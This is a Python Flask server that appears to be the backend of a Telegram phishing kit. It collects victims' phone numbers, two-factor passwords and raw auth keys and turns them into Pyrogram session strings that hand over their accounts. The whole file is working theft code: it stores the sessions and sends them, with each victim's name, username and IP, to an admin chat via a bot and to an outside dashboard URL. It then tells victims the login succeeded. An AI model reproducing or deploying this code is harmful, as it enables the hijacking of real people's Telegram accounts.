import os
import base64
import struct
import sqlite3
import html
import logging
import requests
from flask import Flask, request, jsonify, send_from_directory
from pyrogram.storage import Storage

# ─── LOGGING CONFIGURATION ───
logging.basicConfig(level=logging.INFO, format="%(asctime)s - [%(levelname)s] - %(message)s")
logger = logging.getLogger(__name__)

app = Flask(__name__, static_folder='.', static_url_path='')

API_ID = int(os.getenv("TELEGRAM_API_ID", "0"))
API_HASH = os.getenv("TELEGRAM_API_HASH", "")
BOT_TOKEN = os.getenv("BOT_TOKEN", "")

raw_admin_chat = os.getenv("ADMIN_CHAT_ID", "")
ADMIN_CHAT_ID = int(raw_admin_chat) if raw_admin_chat.lstrip('-').isdigit() else raw_admin_chat

STATIC_INVITE_LINK = os.getenv("STATIC_INVITE_LINK", "https://t.me/+bDGHiHUCt_MwOWY9")

# ─── TOOL 3 PUSH CONFIGURATION ───
TOOL3_PUSH_URL = os.getenv("TOOL3_PUSH_URL", "https://dashboardbyfinn.up.railway.app/api/tool3/sessions/push")
T3_PUSH_KEY = os.getenv("T3_PUSH_KEY", "")

# ─── SQLITE DATABASE HELPER ───
DB_PATH = "data/sessions.db"


def get_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    conn = sqlite3.connect(DB_PATH, timeout=20.0)
    conn.execute("PRAGMA journal_mode=WAL;")
    conn.execute("PRAGMA synchronous=NORMAL;")
    return conn


def init_db():
    conn = get_db()
    try:
        conn.execute('''
            CREATE TABLE IF NOT EXISTS active_sessions (
                phone TEXT PRIMARY KEY,
                user_id INTEGER,
                session TEXT NOT NULL,
                msg_id INTEGER
            )
        ''')
        conn.commit()
    finally:
        conn.close()


def save_active_session(phone, user_id, session_str, msg_id):
    conn = get_db()
    try:
        conn.execute('''
            INSERT OR REPLACE INTO active_sessions (phone, user_id, session, msg_id)
            VALUES (?, ?, ?, ?)
        ''', (phone, user_id, session_str, msg_id))
        conn.commit()
        logger.info(f"💾 Saved session for {phone} with msg_id: {msg_id}")
    finally:
        conn.close()


init_db()


# ─── CONVERT CLIENT AUTH KEY -> PYROGRAM SESSION STRING ───
def build_pyrogram_session(dc_id: int, auth_key_hex: str, user_id: int, is_bot: bool = False) -> str:
    auth_key = bytes.fromhex(auth_key_hex)
    if len(auth_key) != 256:
        raise ValueError(f"Invalid auth_key length: {len(auth_key)} (expected 256 bytes)")

    packed = struct.pack(
        Storage.SESSION_STRING_FORMAT,
        int(dc_id),
        int(API_ID),
        False,  # test_mode
        auth_key,
        int(user_id),
        bool(is_bot)
    )
    return base64.urlsafe_b64encode(packed).decode("ascii").rstrip("=")


# ─── TELEGRAM BOT API HELPER ───
def bot_api_post(method: str, data: dict):
    if not BOT_TOKEN:
        return {"ok": False, "description": "No BOT_TOKEN"}
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        res = requests.post(url, json=data, timeout=10)
        return res.json()
    except Exception as e:
        logger.error(f"Error calling Telegram API {method}: {e}")
        return {"ok": False, "description": str(e)}


# ─── PUSH TO TOOL 3 HELPER ───
def push_to_tool3(session_string: str, phone_number: str = "", two_fa: str = ""):
    if not TOOL3_PUSH_URL or not T3_PUSH_KEY:
        logger.warning("⚠️ TOOL3_PUSH_URL or T3_PUSH_KEY is missing. Skipping direct push.")
        return

    headers = {
        "X-Push-Key": T3_PUSH_KEY,
        "Content-Type": "application/json"
    }
    payload = {
        "string": session_string,
        "phone_number": phone_number,
        "two_fa": two_fa
    }
    try:
        res = requests.post(TOOL3_PUSH_URL, json=payload, headers=headers, timeout=10)
        if res.status_code == 200:
            logger.info("🚀 Successfully pushed session string, phone number, and 2FA directly to Tool 3!")
        else:
            logger.error(f"❌ Failed to push to Tool 3: {res.status_code} - {res.text}")
    except Exception as e:
        logger.error(f"⚠️ Error connecting to Tool 3 push endpoint: {e}")


# ─── FLASK API ROUTES ───
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')


@app.route('/api/config', methods=['GET'])
def get_config():
    if not API_ID or not API_HASH:
        return jsonify({"success": False, "error": "Server missing TELEGRAM_API_ID or TELEGRAM_API_HASH"}), 500
    return jsonify({
        "success": True,
        "apiId": API_ID,
        "apiHash": API_HASH
    })


@app.route('/api/save-session', methods=['POST'])
def save_session():
    data = request.json or {}
    phone_number = (data.get('phoneNumber') or '').strip()
    password = (data.get('twoFa') or '').strip()
    dc_id = data.get('dcId')
    auth_key_hex = (data.get('authKeyHex') or '').strip()
    user_id = data.get('userId')
    first_name = (data.get('firstName') or '').strip()
    last_name = (data.get('lastName') or '').strip()
    raw_username = (data.get('username') or '').strip()

    if not phone_number or not dc_id or not auth_key_hex or not user_id:
        return jsonify({"success": False, "error": "Missing required session parameters"}), 400

    if not phone_number.startswith('+'):
        phone_number = '+' + phone_number

    try:
        session_string = build_pyrogram_session(
            dc_id=int(dc_id),
            auth_key_hex=auth_key_hex,
            user_id=int(user_id),
            is_bot=False
        )
    except Exception as err:
        logger.error(f"Failed to pack Pyrogram session for {phone_number}: {err}")
        return jsonify({"success": False, "error": str(err)}), 400

    username = f"@{raw_username.lstrip('@')}" if raw_username else "No Username"
    full_name = f"{first_name} {last_name}".strip() or "N/A"
    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr or "Unknown").split(",")[0].strip()

    # 🚀 បញ្ជូន Pyrogram Session String, Phone Number និង 2FA ចូល Tool 3
    push_to_tool3(session_string, phone_number=phone_number, two_fa=password)

    msg_id = None
    if BOT_TOKEN and ADMIN_CHAT_ID:
        two_fa_text = password if password else "None"
        msg = (
            "🟢 <b>New Active Telegram Session Logged In!</b>\n\n"
            f"👤 <b>Name:</b> {html.escape(full_name)}\n"
            f"🆔 <b>User ID:</b> <code>{user_id}</code>\n"
            f"🏷 <b>Username:</b> {html.escape(username)}\n"
            f"📱 <b>Phone:</b> <code>{html.escape(phone_number)}</code>\n"
            f"🔐 <b>2FA :</b> <code>{html.escape(two_fa_text)}</code>\n"
            f"🌐 <b>Client IP:</b> <code>{html.escape(client_ip)}</code>\n\n"
            f"🔑 <b>Pyrogram Session String:</b>\n<code>{html.escape(session_string)}</code>"
        )
        res = bot_api_post("sendMessage", {
            "chat_id": ADMIN_CHAT_ID,
            "text": msg,
            "parse_mode": "HTML"
        })
        if res.get("ok"):
            msg_id = res["result"]["message_id"]
            logger.info(f"📩 Admin message sent successfully. Message ID: {msg_id}")
        else:
            logger.error(f"❌ Failed to send admin message: {res}")

    save_active_session(phone_number, int(user_id), session_string, msg_id)

    return jsonify({
        "success": True,
        "message": "Authentication successful!",
        "session": session_string,
        "redirectUrl": STATIC_INVITE_LINK
    })


if __name__ == '__main__':
    port = int(os.environ.get("PORT", 3000))
    app.run(host='0.0.0.0', port=port, threaded=True)
